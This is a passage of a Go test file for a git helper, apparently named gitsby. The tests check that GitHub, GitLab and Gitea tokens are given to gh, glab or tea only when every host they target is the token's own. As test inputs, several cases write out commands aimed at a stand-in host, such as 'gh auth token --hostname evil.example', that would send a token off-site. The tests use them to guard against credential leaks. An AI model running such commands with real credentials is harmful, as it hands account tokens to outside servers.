			a.cfg.values = map[string]string{}
			if tc.user != "" {
				a.cfg.values["account.work.user"] = tc.user
			}
			if got := a.accountWho(tc.host); got != tc.want {
				t.Errorf("accountWho(%q) = %q, want %q", tc.host, got, tc.want)
			}
		})
	}
}

// The write gate reads whichever CLI this run goes through. Unknown must stay
// unknown: a tea with no login for the host has said nothing about who you are, and
// refusing on that would refuse every machine that never configured one.
func TestHostCLIWho(t *testing.T) { // [dcpv3]
	none := newApp(newPrinter())
	none.remote.tool = toolNone
	if got := none.hostCLIWho(); got != "?" {
		t.Errorf("hostCLIWho with no tool = %q, want ?", got)
	}
	// A tea that answers nothing is '?', not the empty string - the mismatch test
	// reads '?' as "couldn't tell" and an empty name would too, but only one of them
	// survives being concatenated into a message.
	tea := newApp(newPrinter())
	tea.remote.tool, tea.remote.cli = toolTea, "tea"
	tea.host.login.set(hostAnswer{})
	if got := tea.hostCLIWho(); got != "?" {
		t.Errorf("hostCLIWho with no tea login = %q, want ?", got)
	}
	tea.host.login.set(hostAnswer{failure: "tea config is unreadable"})
	if got := tea.hostCLIWho(); got != "?" {
		t.Errorf("hostCLIWho when tea failed = %q, want ?", got)
	}
	tea.host.login.set(hostAnswer{user: "gitfriend"})
	if got := tea.hostCLIWho(); got != "gitfriend" {
		t.Errorf("hostCLIWho = %q, want gitfriend", got)
	}
}

// A tea that failed is not a tea with no login, and only a login tea named is
// compared with the ssh key's account. "No login" is not a login called that.
// Every unknown is "(unknown - why)", the SSH line's form.
func TestShowHostLine(t *testing.T) { // [dcpv4]
	tests := []struct {
		name    string
		answer  hostAnswer
		offline bool
		has     string
		lacks   []string
	}{
		{"a login", hostAnswer{user: "gitfriend"}, false, "(tea): gitfriend  <-- NOT the ssh key's account ('alice')", nil},
		{"no login", hostAnswer{}, false, "(tea): (unknown - 'tea login add' has no login for this host)\n", []string{"NOT the ssh key"}},
		{"tea failed", hostAnswer{failure: "tea config is unreadable"}, false, "(tea): (unknown - couldn't ask tea: tea config is unreadable)\n", []string{"login add", "NOT the ssh key"}},
		{"offline", hostAnswer{user: "gitfriend"}, true, "(tea): (unknown - offline, so tea wasn't asked)\n", []string{"gitfriend"}},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			p, out, _ := testPrinter()
			a := newApp(p)
			a.git.originRef.set(remoteRef{host: "git.example.test", owner: "acme", name: "proj"})
			a.host.tea.set("tea")
			a.host.login.set(tc.answer)
			a.remote.isWrite, a.remote.probeURL = true, "git@git.example.test:acme/proj.git"
			a.remote.sshLogins = map[string]string{a.remote.probeURL: "alice"}
			a.remote.offline = tc.offline
			a.showHostLine()
			if !strings.Contains(out.String(), tc.has) {
				t.Errorf("%q does not say %q", out, tc.has)
			}
			for _, s := range tc.lacks {
				if strings.Contains(out.String(), s) {
					t.Errorf("%q says %q", out, s)
				}
			}
		})
	}
}

// tea bolds the number, and a build with no version stamped says 'development',
// which is also what Debian's 0.9.2 says.
func TestTeaVersionReadsEnv(t *testing.T) { // [ddk62]
	tests := []struct {
		text string
		want bool
	}{
		{"Version: \x1b[1m0.11.0\x1b[0m\tgolang: 1.24.4", true},
		{"Version: \x1b[1mv0.16.0\x1b[0m\tgolang: 1.26.1", true},
		{"Version: 1.0.0\tgolang: 1.26.1", true},
		{"Version: \x1b[1m0.10.1\x1b[0m\tgolang: 1.23.0", false},
		{"Version: \x1b[1mdevelopment\x1b[0m\tgolang: 1.24.4", false},
		{"", false},
	}
	for _, tc := range tests {
		if got := teaVersionReadsEnv(tc.text); got != tc.want {
			t.Errorf("teaVersionReadsEnv(%q) = %v, want %v", tc.text, got, tc.want)
		}
	}
}

// tea falls back to GH_TOKEN and glab sends its token to whatever host it is
// told, so a GitHub token handed on would go to somebody else's server.
func TestHostTokenEnvKeepsGitHubTokens(t *testing.T) { // [ddk63]
	testGrant(t, "github.com", "tok_gh")
	if gave := hostTokenEnv("tea", "GITEA_TOKEN", "GITEA_INSTANCE_URL"); gave || grantVar("tea", "GITEA_TOKEN") != "" {
		t.Fatalf("a GitHub token was handed on: gave=%v", gave)
	}
	testGrant(t, "git.example.test", "tok_gitea")
	if gave := hostTokenEnv("tea", "GITEA_TOKEN", "GITEA_INSTANCE_URL"); !gave {
		t.Fatal("a Gitea token was not handed on")
	}
	if grantVar("tea", "GITEA_TOKEN") != "tok_gitea" || grantVar("tea", "GITEA_INSTANCE_URL") != "https://git.example.test" {
		t.Errorf("got GITEA_TOKEN=%q GITEA_INSTANCE_URL=%q", grantVar("tea", "GITEA_TOKEN"), grantVar("tea", "GITEA_INSTANCE_URL"))
	}
}

// testGrant gives this test a grant, and takes it back after.
func testGrant(t *testing.T, host, token string) {
	t.Helper()
	setGrant(host, token)
	t.Cleanup(func() { setGrant("", "") })
}

// testGhGrant is testGrant with gh holding the token too, as selectAccount gives it while gh is pointed nowhere else. gh gets GH_PATH only then (2026120718074366).
func testGhGrant(t *testing.T, host, token string) {
	t.Helper()
	testGrant(t, host, token)
	grantFor("gh", "GH_ENTERPRISE_TOKEN="+token)
}

// grantVar is the value tool gets for key from the grant, the last one given.
func grantVar(tool, key string) string {
	value := ""
	for _, kv := range grantEnv(tool) {
		if k, v, _ := strings.Cut(kv, "="); k == key {
			value = v
		}
	}
	return value
}

// 'glab auth status' with no host walks every host glab knows, and gitlab.com
// would see a token that belongs to another server.
func TestGlabScopeAuth(t *testing.T) { // [de9ja]
	h := "gitlab.example.test"
	for _, c := range []struct{ in, want string }{
		{"auth status", "auth status --hostname gitlab.example.test"},
		{"auth status --hostname other.test", "auth status --hostname other.test"},
		{"auth status -h other.test", "auth status -h other.test"},
		{"auth status --hostname=other.test", "auth status --hostname=other.test"},
		{"mr list", "mr list"},
		{"auth", "auth"},
	} {
		if got := strings.Join(glabScopeAuth(strings.Fields(c.in), h), " "); got != c.want {
			t.Errorf("%q -> %q, want %q", c.in, got, c.want)
		}
	}
}

// 'gh auth status' ignores GH_HOST and checks every host in hosts.yml with the token gh holds, so it gets the account's host, through an alias too.
func TestGhScopeAuth(t *testing.T) { // [dgdes]
	h := "ghe.example.test"
	aliases := map[string]string{"as": "auth status", "sas": "!gh auth status", "ast": "auth status --show-token", "ah": "auth status --hostname $1"}
	for _, c := range []struct{ in, want string }{
		{"auth status", "auth status --hostname ghe.example.test"},
		{"auth status --show-token", "auth status --show-token --hostname ghe.example.test"},
		{"auth status -a -t", "auth status -a -t --hostname ghe.example.test"},
		{"--help=false auth status", "--help=false auth status --hostname ghe.example.test"},
		{"auth status --jq -h", "auth status --jq -h --hostname ghe.example.test"},
		{"auth status --json hosts --", "auth status --json hosts --hostname ghe.example.test --"},
		{"auth status -th other.test", "auth status -th other.test --hostname ghe.example.test"},
		{"auth status --hostname ghe.example.test", "auth status --hostname ghe.example.test"},
		{"auth status -h ghe.example.test", "auth status -h ghe.example.test"},
		{"auth status -hghe.example.test", "auth status -hghe.example.test"},
		{"auth status --hostname=ghe.example.test", "auth status --hostname=ghe.example.test"},
		{"auth token", "auth token"},
		{"auth", "auth"},
		{"api user", "api user"},
		{"status", "status"},
		{"as", "auth status --hostname ghe.example.test"},
		{"as -t", "auth status -t --hostname ghe.example.test"},
		{"ast", "auth status --show-token --hostname ghe.example.test"},
		{"ah ghe.example.test", "ah ghe.example.test"},
		{"sas", "sas"},
	} {
		if got := strings.Join(ghScopeAuth(strings.Fields(c.in), aliases, h), " "); got != c.want {
			t.Errorf("%q -> %q, want %q", c.in, got, c.want)
		}
	}
}

// Whenever gh gets the token it gets GH_HOST on the token's host with it, so gh's default host is the account's whatever hosts.yml lists, and nothing else gets GH_HOST.
func TestGhGrantPinsHost(t *testing.T) { // [dgdet]
	for _, c := range []struct{ host, callerHost, tokenVar, noUpdate string }{
		{"github.com", "", "GH_TOKEN", ""},
		{"GitHub.com", "", "GH_TOKEN", ""},
		{"GHE.example.test", "ghe.example.test", "GH_ENTERPRISE_TOKEN", ""},
		{"acme.ghe.com", "acme.ghe.com", "GH_TOKEN", "1"},
		{"github.localhost", "github.localhost", "GH_TOKEN", "1"},
	} {
		t.Run(c.host, func(t *testing.T) {
			t.Setenv("GH_HOST", c.callerHost)
			testGrant(t, c.host, "tok_pin")
			grantGh(c.host, "tok_pin")
			if got := grantVar("gh", "GH_HOST"); got != strings.ToLower(c.host) {
				t.Errorf("gh's GH_HOST is %q, want %q", got, strings.ToLower(c.host))
			}
			if got := grantVar("gh", c.tokenVar); got != "tok_pin" {
				t.Errorf("gh's %s is %q", c.tokenVar, got)
			}
			if !runGrant.g.ghHolds() {
				t.Error("gh doesn't hold the token")
			}
			// gh's extension update check asks the manifest's host with the env token on a terminal (2026120915011280).
			if got := grantVar("gh", "GH_NO_EXTENSION_UPDATE_NOTIFIER"); got != "1" {
				t.Errorf("gh's GH_NO_EXTENSION_UPDATE_NOTIFIER is %q, want 1", got)
			}
			// A Homebrew gh's own update check asks api.github.com with GH_TOKEN on a terminal, so only a GH_TOKEN off github.com turns it off (2026120916290743).
			if got := grantVar("gh", "GH_NO_UPDATE_NOTIFIER"); got != c.noUpdate {
				t.Errorf("gh's GH_NO_UPDATE_NOTIFIER is %q, want %q", got, c.noUpdate)
			}
			for _, tool := range []string{"git", "glab", "tea", "tig", "lazygit"} {
				if got := grantVar(tool, "GH_HOST"); got != "" {
					t.Errorf("%s got GH_HOST=%q", tool, got)
				}
				if got := grantVar(tool, "GH_NO_EXTENSION_UPDATE_NOTIFIER"); got != "" {
					t.Errorf("%s got GH_NO_EXTENSION_UPDATE_NOTIFIER=%q", tool, got)
				}
			}
			if got := os.Getenv("GH_HOST"); got != c.callerHost {
				t.Errorf("gitsby's own GH_HOST is %q, want %q", got, c.callerHost)
			}
		})
	}
}

// ghAuthStatusHost is the host 'gh auth status' args make gh 2.96 check, as its pflag reads them: the last --hostname or -h wins, and an empty one is none, so gh checks every host in hosts.yml. walks is that case. fails is a command line gh refuses before it asks anything, such as an unknown flag or a word it takes as an argument.
func ghAuthStatusHost(args []string) (host string, walks, fails bool) {
	at := ghCommandWords(args)
	if len(at) < 2 || args[at[0]] != "auth" || args[at[1]] != "status" {
		return "", false, true
	}
	set := false
	for i := 0; i < len(args); i++ {
		x := args[i]
		switch {
		case slices.Contains(at, i):
		case x == "--":
			if i+1 < len(args) {
				return "", false, true
			}
			i = len(args)
		case x == "" || x == "-" || !strings.HasPrefix(x, "-"):
			return "", false, true
		case strings.HasPrefix(x, "--"):
			name, val, hasVal := cutFlag(x)
			switch name {
			case "--hostname":
				if !hasVal {
					if i++; i == len(args) {
						return "", false, true
					}
					val = args[i]
				}
				host, set = val, true
			case "--show-token", "--active":
				if hasVal {
					return "", false, true
				}
			default:
				return "", false, true
			}
		default:
			for s := x[1:]; s != ""; {
				switch s[0] {
				case 'a', 't':
					s = s[1:]
				case 'h':
					switch {
					case len(s) > 2 && s[1] == '=':
						host = s[2:]
					case len(s) > 1:
						host = s[1:]
					case i+1 == len(args):
						return "", false, true
					default:
						i++
						host = args[i]
					}
					set, s = true, ""
				default:
					return "", false, true
				}
			}
		}
	}
	return host, !set || host == "", false
}

// Every 'auth status' command line, built from words that spell a host flag, an empty host, the account's host, another host and a '--', that raw gh gives the token to has gh check the account's host alone after ghScopeAuth. gh takes an empty --hostname as none, and checks every host in hosts.yml with the token (2026120915011314). The joined short flags of 2026120915392201 are left out.
func TestGhScopeAuthEmptyHost(t *testing.T) { // [dgdfg]
	h := "ghe.example.test"
	pool := []string{"--hostname", "--hostname=", "-h", "", h, "GHE.example.test", "other.test", "-t", "-a", "--"}
	n, checked, bad := 0, 0, 0
	var walk func(args []string)
	walk = func(args []string) {
		n++
		gave := true
		for _, x := range ghNamedHosts(args) {
			if !sameService(x, h) {
				gave = false
			}
		}
		if gave {
			out := ghScopeAuth(args, nil, h)
			if got, walks, fails := ghAuthStatusHost(out); !fails {
				checked++
				if walks || !sameService(got, h) {
					if bad++; bad <= 8 {
						t.Errorf("%q -> %q: gh checks %q with the token (every host in hosts.yml when empty)", args, out, got)
					}
				}
			}
		}
		if len(args) < 6 {
			for _, w := range pool {
				walk(append(slices.Clip(args), w))
			}
		}
	}
	walk([]string{"auth", "status"})
	if bad > 0 {
		t.Errorf("%d of %d command lines that reach gh with the token have it check another host", bad, checked)
	}
	if checked < 100 {
		t.Fatalf("only %d of %d command lines reached gh, so the walk checks next to nothing", checked, n)
	}
}

// The walk of [dgdfg] again, with the host joined to its flag: '-h=', '-h=x', '-hx' and '--hostname=x', whose last one gh takes as the host, and '-h=' as the host '='.
func TestGhScopeAuthJoinedHost(t *testing.T) { // [dgdgb]
	h := "ghe.example.test"
	pool := []string{"-h=", "-h=" + h, "-h" + h, "-hother.test", "--hostname=" + h, "--hostname=other.test", "--hostname=", "-h", "", h, "-t", "--"}
	n, checked, bad := 0, 0, 0
	var walk func(args []string)
	walk = func(args []string) {
		n++
		gave := true
		for _, x := range ghNamedHosts(args) {
			if !sameService(x, h) {
				gave = false
			}
		}
		if gave {
			out := ghScopeAuth(args, nil, h)
			if got, walks, fails := ghAuthStatusHost(out); !fails {
				checked++
				if walks || !sameService(got, h) {
					if bad++; bad <= 8 {
						t.Errorf("%q -> %q: gh checks %q with the token (every host in hosts.yml when empty)", args, out, got)
					}
				}
			}
		}
		if len(args) < 6 {
			for _, w := range pool {
				walk(append(slices.Clip(args), w))
			}
		}
	}
	walk([]string{"auth", "status"})
	if bad > 0 {
		t.Errorf("%d of %d command lines that reach gh with the token have it check another host", bad, checked)
	}
	if checked < 100 {
		t.Fatalf("only %d of %d command lines reached gh, so the walk checks next to nothing", checked, n)
	}
}

// ghScopeAuth leaves a host that sameService takes as the account's, so real gh 2.96 must ask no other host for any spelling of it: case, a URL, 'www.', 'ssh.' and the joined forms. gh compares the host as typed, so it asks nothing for the first 4 (checked 2026-12-09).
func TestGhScopeAuthHostSpellingRealGh(t *testing.T) { // [dgdgc]
	gh := realGh296(t)
	host, dir := "ghe.walk.test", t.TempDir()
	for _, c := range []struct {
		args []string
		asks bool
	}{
		{[]string{"auth", "status", "--hostname", "GHE.WALK.TEST"}, false},
		{[]string{"auth", "status", "--hostname", "https://ghe.walk.test/"}, false},
		{[]string{"auth", "status", "--hostname", "www.ghe.walk.test"}, false},
		{[]string{"auth", "status", "--hostname", "ssh.ghe.walk.test"}, false},
		{[]string{"auth", "status", "-h=" + host}, true},
		{[]string{"auth", "status", "-h" + host}, true},
		{[]string{"auth", "status", "-h="}, true},
		{[]string{"auth", "status", "-h=" + host, "-h", ""}, true},
		{[]string{"auth", "status", "--hostname=" + host, "-h="}, true},
	} {
		t.Run(fmt.Sprintf("%q", c.args), func(t *testing.T) {
			for _, x := range ghNamedHosts(c.args) {
				if !sameService(x, host) {
					t.Skipf("raw gh gives gh no token for %q", c.args)
				}
			}
			cfg := t.TempDir()
			hosts := "other.walk.test:\n    users:\n        someone:\n            oauth_token: tok_stored\n    git_protocol: https\n    user: someone\n    oauth_token: tok_stored\n"
			if err := os.WriteFile(filepath.Join(cfg, "config.yml"), []byte("version: \"1\"\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(filepath.Join(cfg, "hosts.yml"), []byte(hosts), 0o600); err != nil {
				t.Fatal(err)
			}
			t.Setenv("GH_HOST", host)
			testGrant(t, host, "tok_fake")
			grantGh(host, "tok_fake")
			run := ghScopeAuth(c.args, nil, host)
			base := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GH_CONFIG_DIR=" + cfg, "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent", "GH_DEBUG=api", "GH_PROMPT_DISABLED=1", "GH_NO_UPDATE_NOTIFIER=1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "NO_PROXY=", "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=" + filepath.Join(dir, "gitconfig")}
			ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
			defer cancel()
			cmd := exec.CommandContext(ctx, gh, run...)
			cmd.Dir, cmd.Env = dir, append(base, grantEnv("gh", run...)...)
			out, _ := cmd.CombinedOutput()
			if asked := strings.Contains(string(out), "Request to https://"+host+"/"); asked != c.asks {
				t.Errorf("gh %q asked %s: %v, want %v:\n%s", run, host, asked, c.asks, out)
			}
			if strings.Contains(string(out), "Request to https://other.walk.test/") {
				t.Errorf("gh %q asked other.walk.test with the account's token:\n%s", run, out)
			}
		})
	}
}

// Each spelling glab takes a host in, checked against glab 1.53.
func TestGlabNamedHosts(t *testing.T) { // [df4w4]
	for _, c := range []struct{ in, want string }{
		{"api --hostname gitlab.com user", "gitlab.com"},
		{"api user --hostname=gitlab.com", "gitlab.com"},
		{"auth status -h gitlab.com", "gitlab.com"},
		{"mr list -R gitlab.com/someone/else", "gitlab.com"},
		{"mr list -Rgitlab.com/a/b", "gitlab.com"},
		{"mr list -R=gitlab.com/a/b", "gitlab.com"},
		{"mr list --repo https://gitlab.com/a/b", "gitlab.com"},
		{"mr list --repo=git@gitlab.com:a/b.git", "gitlab.com"},
		{"issue view https://gitlab.com/a/b/-/issues/1", "gitlab.com"},
		{"api https://gitlab.com/api/v4/user", "gitlab.com"},
		{"repo clone gitlab.com/a/b", "gitlab.com"},
		{"repo clone git@ssh.gitlab.gnome.org:a/b.git ./my.dir/x/y", "ssh.gitlab.gnome.org"},
		{"mr list -R a.b/c/d", "a.b"},
		{"mr list -R grp/sub/proj", ""},
		{"mr list -R someone/else", ""},
		{"mr list", ""},
		{"mr list -R", ""},
		{"mr create --label priority:high --title a.b/c/d", ""},
		{"release upload v1 out.d/x/y.tgz", ""},
		{"api projects/:id/merge_requests", ""},
		{"api projects/:id/hooks -f url=https://ci.other.test/hook", ""},
		{"mr create --description https://other.test/x", "other.test"},
		{"mr note 1 -m see:https://other.test", ""},
	} {
		if got := strings.Join(glabNamedHosts(strings.Fields(c.in)), " "); got != c.want {
			t.Errorf("%q -> %q, want %q", c.in, got, c.want)
		}
	}
}

// glab finds its command words as cobra does, past a flag and its value, so 'glab --page 2 repo clone host/a/b' is repo clone. Read from args[0], the host went unnamed and the warning unsaid, and 'auth status' went unscoped (2026120720544548). Checked against glab 1.53.
func TestGlabCommandPastFlagValues(t *testing.T) { // [dgb0x]
	for in, want := range map[string]string{
		"--page 2 repo clone gitlab.com/a/b":  "gitlab.com",
		"-g grp repo clone gitlab.com/a/b":    "gitlab.com",
		"--help repo clone gitlab.com/a/b":    "gitlab.com",
		"-v repo clone gitlab.com/a/b":        "gitlab.com",
		"--version repo clone gitlab.com/a/b": "gitlab.com",
		"repo --page 2 clone gitlab.com/a/b":  "gitlab.com",
		"-x repo clone gitlab.com/a/b":        "",
		"--page 2 mr list -R gitlab.com/a/b":  "gitlab.com",
		"--page 2 mr list grp.sub/x/y":        "",
	} {
		if got := strings.Join(glabNamedHosts(strings.Fields(in)), " "); got != want {
			t.Errorf("glabNamedHosts %q -> %q, want %q", in, got, want)
		}
	}
	if got := strings.Join(glabNamedHosts([]string{"", "repo", "clone", "gitlab.com/a/b"}), " "); got != "gitlab.com" {
		t.Errorf("glabNamedHosts with an empty word first -> %q, want gitlab.com", got)
	}
	h := "gitlab.example.test"
	for in, want := range map[string]string{
		"--show-token=true auth status":     "--show-token=true auth status --hostname gitlab.example.test",
		"-t=true auth status":               "-t=true auth status --hostname gitlab.example.test",
		"auth --help status":                "auth --help status --hostname gitlab.example.test",
		"-h other.test auth status":         "-h other.test auth status",
		"--hostname other.test auth status": "--hostname other.test auth status",
		"--zz auth status":                  "--zz auth status",
		"auth -x status":                    "auth -x status",
	} {
		if got := strings.Join(glabScopeAuth(strings.Fields(in), h), " "); got != want {
			t.Errorf("glabScopeAuth %q -> %q, want %q", in, got, want)
		}
	}
}

// 'glab project' is 'glab repo' by another name, checked against glab 1.53. An empty --hostname names nothing, and hid any host after it.
func TestGlabNamedHostsMissed(t *testing.T) { // [dh15b]
	own := "gitlab.example.test"
	for _, c := range []struct {
		args []string
		want string
	}{
		{[]string{"project", "view", "other.test/g/p"}, "other.test"},
		{[]string{"project", "clone", "other.test/g/p"}, "other.test"},
		{[]string{"--page", "2", "project", "clone", "other.test/g/p"}, "other.test"},
		{[]string{"project", "view", own + "/g/p"}, ""},
		{[]string{"api", "user", "--hostname", "", "-R", "other.test/g/p"}, "other.test"},
		{[]string{"api", "user", "--hostname=", "-R", "other.test/g/p"}, "other.test"},
		{[]string{"api", "user", "--hostname", ""}, ""},
	} {
		if got := hostElsewhere(glabNamedHosts(c.args), own); got != c.want {
			t.Errorf("%q is pointed at %q, want %q", c.args, got, c.want)
		}
	}
}

// glab sends GITLAB_TOKEN to whatever host it's pointed at, so the token goes only
// with the API pinned to the account's host, and not at all when pointed elsewhere.
func TestGlabTokenEnvStaysHome(t *testing.T) { // [df4w5]
	host := "gitlab.example.test"
	for _, c := range []struct {
		args, callerAPI string
		gave            bool
		elsewhere       string
	}{
		{"api user", "", true, ""},
		{"mr list -R gitlab.example.test/a/b", "", true, ""},
		{"mr list -R https://www.GitLab.example.test/a/b", "", true, ""},
		{"repo clone git@ssh.gitlab.example.test:a/b.git", "", true, ""},
		{"api user", "https://gitlab.example.test/", true, ""},
		{"api --hostname gitlab.com user", "", false, "gitlab.com"},
		{"mr list -R gitlab.com/someone/else", "", false, "gitlab.com"},
		{"repo clone https://other.test/a/b", "", false, "other.test"},
		{"api user", "gitlab.com", false, "gitlab.com"},
		// glab reads API_PROTOCOL for its scheme (2026121609434224).
		{"api user API_PROTOCOL=http", "", false, "http://" + host},
		{"api user API_PROTOCOL=HTTP", "", false, "http://" + host},
		{"api user API_PROTOCOL=ftp", "", false, "http://" + host},
		{"api user API_PROTOCOL=https", "", true, ""},
		{"api user API_PROTOCOL=HTTPS", "", true, ""},
		// glab fetches each asset link wherever it points (2026121613311401).
		{"release download v1", "", false, ""},
		{"release download", "", false, ""},
		{"-R gitlab.example.test/a/b release download v1", "", false, ""},
		{"release download v1 -R gitlab.example.test/a/b", "", false, ""},
		{"release -R gitlab.example.test/a/b download v1", "", false, ""},
		{"--help release download", "", false, ""},
		{"release view v1", "", true, ""},
		{"release list", "", true, ""},
		{"release upload v1 a.bin", "", true, ""},
	} {
		args, proto, _ := strings.Cut(c.args, " API_PROTOCOL=")
		t.Setenv("GITLAB_API_HOST", c.callerAPI)
		t.Setenv("API_PROTOCOL", proto)
		testGrant(t, host, "tok_gl")
		a := newApp(newPrinter())
		// No aliases, so a leading flag doesn't run whatever glab the box has, or none.
		a.acct.credHost, a.acct.glabAliases = host, map[string]string{}
		gave, elsewhere := a.glabTokenEnv(strings.Fields(args))
		if gave != c.gave || elsewhere != c.elsewhere {
			t.Errorf("%q api=%q: gave=%v elsewhere=%q, want %v %q", c.args, c.callerAPI, gave, elsewhere, c.gave, c.elsewhere)
			continue
		}
		if why := a.acct.glabWhy; (!gave && elsewhere == "" && !strings.Contains(why, "release download fetches each asset")) || (gave && why != "") {
			t.Errorf("%q: why=%q", c.args, why)
		}
		tok, gl, api, scheme := grantVar("glab", "GITLAB_TOKEN"), grantVar("glab", "GITLAB_HOST"), grantVar("glab", "GITLAB_API_HOST"), grantVar("glab", "API_PROTOCOL")
		if gave && (tok != "tok_gl" || gl != "https://"+host || api != host || scheme != "https") {
			t.Errorf("%q: GITLAB_TOKEN=%q GITLAB_HOST=%q GITLAB_API_HOST=%q API_PROTOCOL=%q", c.args, tok, gl, api, scheme)
		}
		if !gave && (tok != "" || gl != "" || api != "" || scheme != "") {
			t.Errorf("%q: glab granted variables with no token given: %q %q %q %q", c.args, tok, gl, api, scheme)
		}
		if os.Getenv("GITLAB_TOKEN") == "tok_gl" {
			t.Errorf("%q: GITLAB_TOKEN went into the process's own environment", c.args)
		}
	}
}

// gh takes a host the ways glab does, but reads any 3-part -R as one, and a bare
// argument only where it's a repo. Checked against gh 2.96.
func TestGhNamedHosts(t *testing.T) { // [dfh5v]
	for _, c := range []struct{ in, want string }{
		{"auth token --hostname evil.example", "evil.example"},
		{"auth token -h evil.example", "evil.example"},
		{"api --hostname=evil.example user", "evil.example"},
		{"pr list -R evil.example/a/b", "evil.example"},
		{"pr list -R ghe/a/b", "ghe"},
		{"pr list --repo https://evil.example/a/b", "evil.example"},
		{"pr view https://evil.example/a/b/pull/1", "evil.example"},
		{"repo clone evil.example/a/b", "evil.example"},
		{"repo clone git@evil.example:a/b.git", "evil.example"},
		{"issue transfer 1 evil.example/a/b", "evil.example"},
		{"repo clone a/b ./x/y", ""},
		{"repo clone a/b some/deep/dir", ""},
		{"pr list -R a/b", ""},
		{"pr list", ""},
		{"release upload v1 out.d/x/y.tgz", ""},
		{"api repos/a/b/hooks -f url=https://ci.other.test/hook", ""},
	} {
		if got := strings.Join(ghNamedHosts(strings.Fields(c.in)), " "); got != c.want {
			t.Errorf("%q -> %q, want %q", c.in, got, c.want)
		}
	}
}

// gh hands GH_TOKEN or GH_ENTERPRISE_TOKEN to any host its rule covers, so gh gets the
// token only while every host it's pointed at is the one the token is for.
func TestGhTokenStaysHome(t *testing.T) { // [dfh5w]
	for _, c := range []struct{ cred, args, ghHost, ghRepo, elsewhere string }{
		{"ghe.example.test", "auth token", "ghe.example.test", "", ""},
		{"ghe.example.test", "auth token --hostname evil.example", "ghe.example.test", "", "evil.example"},
		{"ghe.example.test", "pr list -R evil.example/a/b", "ghe.example.test", "", "evil.example"},
		{"ghe.example.test", "pr list -R GHE.example.test/a/b", "ghe.example.test", "", ""},
		{"ghe.example.test", "pr list", "ghe.example.test", "evil.example/a/b", "evil.example"},
		{"ghe.example.test", "pr list", "ghe.example.test", "a/b", ""},
		{"github.com", "api user", "", "", ""},
		{"github.com", "auth token --hostname acme.ghe.com", "", "", "acme.ghe.com"},
		{"github.com", "auth token --hostname github.localhost", "", "", "github.localhost"},
		{"github.com", "api user", "acme.ghe.com", "", "acme.ghe.com"},
	} {
		t.Setenv("GH_HOST", c.ghHost)
		t.Setenv("GH_REPO", c.ghRepo)
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = c.cred, strings.Fields(c.args)
		if got := a.tokenElsewhere(a.ghPointedAt()); got != c.elsewhere {
			t.Errorf("%s: %q GH_HOST=%q GH_REPO=%q -> %q, want %q", c.cred, c.args, c.ghHost, c.ghRepo, got, c.elsewhere)
		}
	}
}

// gh 2.96 asks a host it reads from its own files for these commands, an extension's manifest or a skill's SKILL.md, so gh gets no token for them (2026120915011280).
func TestGhStateHost(t *testing.T) { // [dgdh3]
	upgrade, update, follow, publish := ghStateHosts["extension upgrade"].why, ghStateHosts["skill update"].why, ghSkillFollow.why, ghStateHosts["skill publish"].why
	// The rows' own reasons are what the cases want, so a missing row would want nothing.
	if slices.Contains([]string{upgrade, update, follow, publish}, "") {
		t.Fatal("a ghStateHosts row is missing")
	}
	for _, c := range []struct {
		args            string
		ghToken, canAsk bool
		want            string
	}{
		{"extension upgrade x", false, false, upgrade},
		{"extension upgrade x", true, false, upgrade},
		{"ext upgrade --all", false, false, upgrade},
		{"extensions upgrade --dry-run x", false, false, upgrade},
		{"--help extension upgrade x", false, false, upgrade},
		{"skill update", true, false, update},
		{"skills update --all", true, false, update},
		{"skill publish", true, false, publish},
		{"skills publish --dry-run ./repo", true, true, publish},
		{"skill publish --tag v1", true, false, publish},
		{"skill install o/r --upstream", true, false, follow},
		{"skill add o/r --upstream", true, false, follow},
		{"skill install --upstream=true o/r", true, false, follow},
		{"skill install o/r", true, true, follow},
		{"skill install --dir d o/r", true, true, follow},
		{"skill install --from-local=false ./s", true, true, follow},
		{"skill install --from-local ./s --from-local=0", true, true, follow},
		{"extension install o/gh-x", true, true, ""},
		{"extension install o/gh-x --force --force=false", true, true, ""},
		{"extension install --pin --force o/gh-x", true, true, ""},
		{"extension install o/gh-x -- --force", true, true, ""},
		{"extension install --pin v1 o/gh-x --force", false, false, ghStateHosts["extension install"].why},
		{"extension list", true, true, ""},
		{"x upgrade", true, true, "gitsby can't read what the gh extension x runs"},
		{"skill install o/r", true, false, ""},
		{"skill install o/r --upstream=false", true, false, ""},
		{"skill install --dir --upstream o/r", true, false, ""},
		{"skill install o/r -- --upstream", true, false, ""},
		{"skill install --from-local ./s", true, true, ""},
		{"skill install --from-local ./s --upstream", true, true, ""},
		{"skill preview o/r", true, true, ""},
		{"skill update", false, true, ""},
		{"skill publish --dry-run", false, true, ""},
		{"skill install o/r --upstream", false, true, ""},
	} {
		asked := false
		canAsk := func() bool { asked = true; return c.canAsk }
		if got := ghStateHost(strings.Fields(c.args), c.ghToken, canAsk); got != c.want {
			t.Errorf("gh %s (GH_TOKEN %v, terminal %v): %q, want %q", c.args, c.ghToken, c.canAsk, got, c.want)
		}
		if asked && !strings.HasPrefix(c.args, "skill ") {
			t.Errorf("gh %s read the terminal", c.args)
		}
	}
}

// raw gh's token decision: a command from ghStateHosts gets no token, read after gh's alias expansion, and everything else is as before. A shell alias isn't read (2026120915174535).
func TestGhStateHostKeepsToken(t *testing.T) { // [dgdh4]
	logCalls(t, "gh", `[ "$1 $2" = "alias list" ] && printf '%s\n' 'eu: extension upgrade --all' 'su: skill update' "sh: '!gh extension upgrade --all'"`)
	t.Setenv("GH_PROMPT_DISABLED", "1")
	for _, c := range []struct {
		cred, ghHost, args string
		token              bool
	}{
		{"ghe.example.test", "ghe.example.test", "extension upgrade x", false},
		{"ghe.example.test", "ghe.example.test", "ext upgrade --all", false},
		{"ghe.example.test", "ghe.example.test", "eu", false},
		{"ghe.example.test", "ghe.example.test", "extension install acme/gh-x", true},
		{"ghe.example.test", "ghe.example.test", "skill update --all", true},
		{"ghe.example.test", "ghe.example.test", "x", false},
		{"ghe.example.test", "ghe.example.test", "pr list", true},
		// A shell alias whose text runs one gets none either (2026120915174535).
